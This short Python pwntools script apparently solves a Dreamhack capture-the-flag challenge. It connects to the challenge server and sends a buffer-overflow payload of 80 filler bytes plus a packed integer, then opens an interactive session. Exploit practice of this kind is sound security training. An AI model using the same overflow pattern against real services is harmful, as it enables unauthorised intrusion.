from pwn import *

# p = process("./chall")
r = remote("host3.dreamhack.games", 9000)
context.log_level="debug"

payload = b"A"*80 + p64(1)
r.sendlineafter("Your Input: ",payload)
r.interactive()